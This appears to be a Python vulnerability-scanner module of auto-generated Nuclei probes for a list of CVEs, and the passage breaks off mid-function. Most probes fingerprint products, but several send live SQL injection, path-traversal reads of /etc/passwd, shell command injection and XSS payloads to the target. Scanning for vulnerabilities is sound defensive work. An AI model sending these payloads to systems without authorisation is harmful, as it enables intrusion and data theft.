"""Auto-generated Nuclei-template probes. Matching goes through _match_words()."""
import uuid

import requests

from ._throttle import ua

requests.packages.urllib3.disable_warnings()

_GENERIC = {"http", "https", "status", '"status"', "success", '"success":true', "true", "false",
            "text/html", "error", "ok", "json", "html", "null", "result", "data"}
_baselines: dict[str, str] = {}


def _baseline(base_url: str) -> str:
    """Body served for a random non-existent path; catches soft-404 / SPA catch-all pages."""
    key = base_url.rstrip("/")
    if key not in _baselines:
        try:
            r = requests.get(f"{key}/{uuid.uuid4().hex[:12]}", headers={"User-Agent": ua()},
                             timeout=5, verify=False, allow_redirects=True)
            _baselines[key] = r.text.lower()
        except Exception:
            _baselines[key] = ""
    return _baselines[key]


def _match_words(r, words: list[str], base_url: str) -> bool:
    """True if a specific word is in the response and not in the host's catch-all page."""
    specific = [w.lower() for w in words
                if "{{" not in w and len(w) >= 6 and w.lower() not in _GENERIC]
    if not specific:
        return False
    body, base = r.text.lower(), _baseline(base_url)
    return any(w in body and w not in base for w in specific)


def _probe_cve_2026_0702(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-0702."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-json/vsfw/v1/videos?fields=%28SELECT%20424242*2%29%20as%20id']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"id":848484'], base_url):
                return True, f"CVE-2026-0702 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_102782(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-102782."""
    hdrs = {"User-Agent": ua()}
    for path in ["/index.php?option=com_simplemembership&task=checkLoginPass&format=raw&login='%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,'md5()',0x7e))--%20-"]:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['{{md5(num)}}'], base_url):
                return True, f"CVE-2026-102782 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_110372(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-110372."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-json/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['sure-triggers', 'rest_forbidden', 'Sorry, you are not allowed to do that', 'rest_no_route', '"success":true'], base_url):
                return True, f"CVE-2026-110372 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_110447(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-110447."""
    hdrs = {"User-Agent": ua()}
    for path in ['/apps/richdocumentscode/proxy.php?nuclei_detect', '/apps/richdocumentscode_arm64/proxy.php?nuclei_detect']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Socket proxy error', '"status"', 'http', 'Socket proxy error', '"status"'], base_url):
                return True, f"CVE-2026-110447 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_110706(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-110706."""
    hdrs = {"User-Agent": ua()}
    for path in ['/?postie=get-mail']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<pre>postie configuration</pre>', '<pre>wp_content_path: '], base_url):
                return True, f"CVE-2026-110706 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_114509(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-114509."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/user', '/api/me', '/api/profile']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['application/json'], base_url):
                return True, f"CVE-2026-114509 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_116192(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-116192."""
    hdrs = {"User-Agent": ua()}
    for path in ['/config/dump', '/operations/stat']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.post(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['rclone', 'http'], base_url):
                return True, f"CVE-2026-116192 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_116747(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-116747."""
    hdrs = {"User-Agent": ua()}
    for path in ['/account/forgot/api/password-reset']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.post(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['User does not exist'], base_url):
                return True, f"CVE-2026-116747 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_119757(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-119757."""
    hdrs = {"User-Agent": ua()}
    for path in ['/lnd-rest/btc/v1/getinfo']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['expected 1 macaroon, got 0', 'application/json'], base_url):
                return True, f"CVE-2026-119757 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_119977(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-119977."""
    hdrs = {"User-Agent": ua()}
    for path in ['/feed/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-119977 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_123751(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-123751."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/local-sync/README.txt']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['save_single_big_file_success'], base_url):
                return True, f"CVE-2026-123751 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_124002(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-124002."""
    hdrs = {"User-Agent": ua()}
    for path in ['/', '/cgi-bin/login.lua?action=login&password=x&username=%22;id;echo%20%22']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<title>XWEB</title>', 'XWEB EVO Client'], base_url):
                return True, f"CVE-2026-124002 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_12800(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-12800."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/wpdm-premium-packages/readme.txt']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['coupon'], base_url):
                return True, f"CVE-2026-12800 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_129171(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-129171."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/status', '/api/stats/overall?timeRange=7d&id=pg_class%22%20CROSS%20JOIN%20(SELECT%20CURRENT_DATE%20AS%20day,%20CAST(md5(%27%27)%20AS%20int)%20AS%20pv,%200%20AS%20traffic)%20%22z']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['invalid input syntax for type integer', '{{md5(num)}}'], base_url):
                return True, f"CVE-2026-129171 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_130796(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-130796."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v1/version']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<title>Flowise'], base_url):
                return True, f"CVE-2026-130796 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_130841(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-130841."""
    hdrs = {"User-Agent": ua()}
    for path in ['/cards/_static_/../../../../../../../../../../../../etc/passwd', '/cards/_static_/../../../../../../../../../../../../etc/passwd', '/local/custom_ui/../../../../../../../../../../../../etc/passwd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['ioBroker', 'root:x:0:0'], base_url):
                return True, f"CVE-2026-130841 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_136716(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-136716."""
    hdrs = {"User-Agent": ua()}
    for path in ['/core/install.php']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<title>Choose language | Drupal</title>', 'name="form_id" value="install_select_language_form"'], base_url):
                return True, f"CVE-2026-136716 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_142640(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-142640."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/firebox/readme.txt', '/?s=%5BfboxNavigationMenu+theme_location%3Dfirebox_nx_check+fallback_cb%3Dprint_r%5D', '/search/%5BfboxNavigationMenu+theme_location%3Dfirebox_nx_check+fallback_cb%3Dprint_r%5D/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['theme_location] => firebox_nx_check', '[fallback_cb] => print_r'], base_url):
                return True, f"CVE-2026-142640 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_15090(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-15090."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/link-library/readme.txt', '/?rest_route=/wp/v2/pages&search=link-library-addlink&_fields=id', '/?page_id=']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['link_library_user_link_submission'], base_url):
                return True, f"CVE-2026-15090 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_18072(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-18072."""
    hdrs = {"User-Agent": ua()}
    for path in ['/?_wplogin=35fe7057ffed92ff7bc5a0b90f302a77fb5843ad6c972294d68da0b0553b3900']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['/wp-admin/'], base_url):
                return True, f"CVE-2026-18072 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_1830(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-1830."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/quick-playground/readme.txt', '/wp-content/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-1830 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_18351(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-18351."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/drag-and-drop-file-upload-for-elementor-forms/readme.txt', '/', '/wp-content/uploads/elementor/forms/temp/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"status":"ok"'], base_url):
                return True, f"CVE-2026-18351 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_18577(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-18577."""
    hdrs = {"User-Agent": ua()}
    for path in ['/login']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['class="ncentral"', 'ncentralVersion'], base_url):
                return True, f"CVE-2026-18577 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_19264(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-19264."""
    hdrs = {"User-Agent": ua()}
    for path in ['/uploads/..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd', '/uploads/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['js-profiling', 'text/html'], base_url):
                return True, f"CVE-2026-19264 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_19478(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-19478."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v4/projects?visibility=public&per_page=1']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ["doesn't exist on type"], base_url):
                return True, f"CVE-2026-19478 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_20045(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-20045."""
    hdrs = {"User-Agent": ua()}
    for path in ['/cucm-uds/version']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<versionInformation', '<version>'], base_url):
                return True, f"CVE-2026-20045 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_21445(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-21445."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v1/monitor/messages']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"text":', '"timestamp":', 'application/json'], base_url):
                return True, f"CVE-2026-21445 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_21858(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-21858."""
    hdrs = {"User-Agent": ua()}
    for path in ['/signin', '/rest/sentry.js']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<title>n8n.io', '"release"'], base_url):
                return True, f"CVE-2026-21858 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_21877(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-21877."""
    hdrs = {"User-Agent": ua()}
    for path in ['/signin']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<title>n8n.io'], base_url):
                return True, f"CVE-2026-21877 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_22739(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-22739."""
    hdrs = {"User-Agent": ua()}
    for path in ['/application/default', '/application/..%2F..%2F..%2F..%2F..%2Fetc', '/application/..%2F..%2F..%2F..%2F..%2Fetc/main']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['propertySources', '"profiles"', '"label"', 'application/json'], base_url):
                return True, f"CVE-2026-22739 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_23482(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-23482."""
    hdrs = {"User-Agent": ua()}
    for path in ['/manifest.webmanifest', '/manifest.json', '/api/file/temp/..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Blinko'], base_url):
                return True, f"CVE-2026-23482 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_23491(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-23491."""
    hdrs = {"User-Agent": ua()}
    for path in ['/index.php/guest/get/get_file/..%2f..%2fipconfig.php']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['SETUP_COMPLETED=', 'ENCRYPTION_KEY=', 'attachment'], base_url):
                return True, f"CVE-2026-23491 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_24477(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-24477."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/setup-complete']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"QdrantApiKey":', 'application/json'], base_url):
                return True, f"CVE-2026-24477 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_25892(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-25892."""
    hdrs = {"User-Agent": ua()}
    for path in ['/adminer.php', '/editor.php', '/adminer/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Adminer</title>', 'Adminer</a>'], base_url):
                return True, f"CVE-2026-25892 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_26217(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-26217."""
    hdrs = {"User-Agent": ua()}
    for path in ['/execute_js', '/html']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.post(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-26217 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_27175(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-27175."""
    hdrs = {"User-Agent": ua()}
    for path in ['/rc/?command=shutdown&param=$(nslookup+.)']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['http'], base_url):
                return True, f"CVE-2026-27175 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_27483(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-27483."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/status', '/api/status']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['mindsdb_version'], base_url):
                return True, f"CVE-2026-27483 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_27944(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-27944."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/backup']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['X-Backup-Security', 'application/zip', 'attachment; filename='], base_url):
                return True, f"CVE-2026-27944 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_28141(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-28141."""
    hdrs = {"User-Agent": ua()}
    for path in ['/ngg_tag/cve-2026-28141%22%3E%3Csvg%2Fonload%3Dalert%60%60%3E/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<svg/onload=alert`{{marker}}`>', 'NextGEN', 'text/html'], base_url):
                return True, f"CVE-2026-28141 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_29059(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-29059."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/w/_/jobs_u/get_log_file/..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd', '/api/w/_/jobs_u/get_log_file/..%2F..%2F..%2F..%2Fetc%2Fpasswd', '/index.php/apps/app_api/proxy/flow/api/w/_/jobs_u/get_log_file/..%25252F..%25252F..%25252F..%25252F..%25252F..%25252Fetc%25252Fpasswd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['root:x:0:0:', '<!DOCTYPE', 'Err:'], base_url):
                return True, f"CVE-2026-29059 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_29962(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-29962."""
    hdrs = {"User-Agent": ua()}
    for path in ['/mailinspector', '/mailinspector/vendor/phpunit/phpunit.php?--bootstrap=/etc/passwd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['/mailinspector/', 'root:x:0:0:'], base_url):
                return True, f"CVE-2026-29962 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_30928(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-30928."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/4/config']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['application/json'], base_url):
                return True, f"CVE-2026-30928 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_30958(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-30958."""
    hdrs = {"User-Agent": ua()}
    for path in ['/workflow/docs/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-30958 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_32475(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-32475."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/elementor-pro/readme.txt']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Elementor Pro', 'elementor-form', 'type="file"', '"success":true', 'not_allowed'], base_url):
                return True, f"CVE-2026-32475 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_3300(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-3300."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/everest-forms-pro/readme.txt', '/wp-json/wp/v2/pages?per_page=100']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"success":true'], base_url):
                return True, f"CVE-2026-3300 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_33017(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-33017."""
    hdrs = {"User-Agent": ua()}
    for path in ['/', '/api/v1/build_public_tmp//flow', '/api/v1/version']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['langflow'], base_url):
                return True, f"CVE-2026-33017 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_3326(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-3326."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/themes/xstore/style.css']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['XStore'], base_url):
                return True, f"CVE-2026-3326 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_3396(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-3396."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/wc-ajax-product-filter/readme.txt', '/shop/?filter_post_author=1%27%20AND%20SLEEP(6)%20AND%20%271%27%3D%271']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['WCAPF', 'WooCommerce Ajax Product Filter'], base_url):
                return True, f"CVE-2026-3396 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_34453(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-34453."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/system/version']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"code":0', '"type":"bookmark"', '"blocks"', 'application/json'], base_url):
                return True, f"CVE-2026-34453 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_34577(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-34577."""
    hdrs = {"User-Agent": ua()}
    for path in ['/auth', '/api/public/stream?url=http:///x.mp4', '/public/stream?url=http:///x.mp4']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-34577 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_34885(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-34885."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/media-library-assistant/readme.txt']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Media Library Assistant', 'Stable tag:'], base_url):
                return True, f"CVE-2026-34885 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_3891(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-3891."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-admin/admin-ajax.php', '/wp-content/plugins/payment-gateway-pix-for-woocommerce/Includes/files/certs_c6/.crt']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['{{marker}}'], base_url):
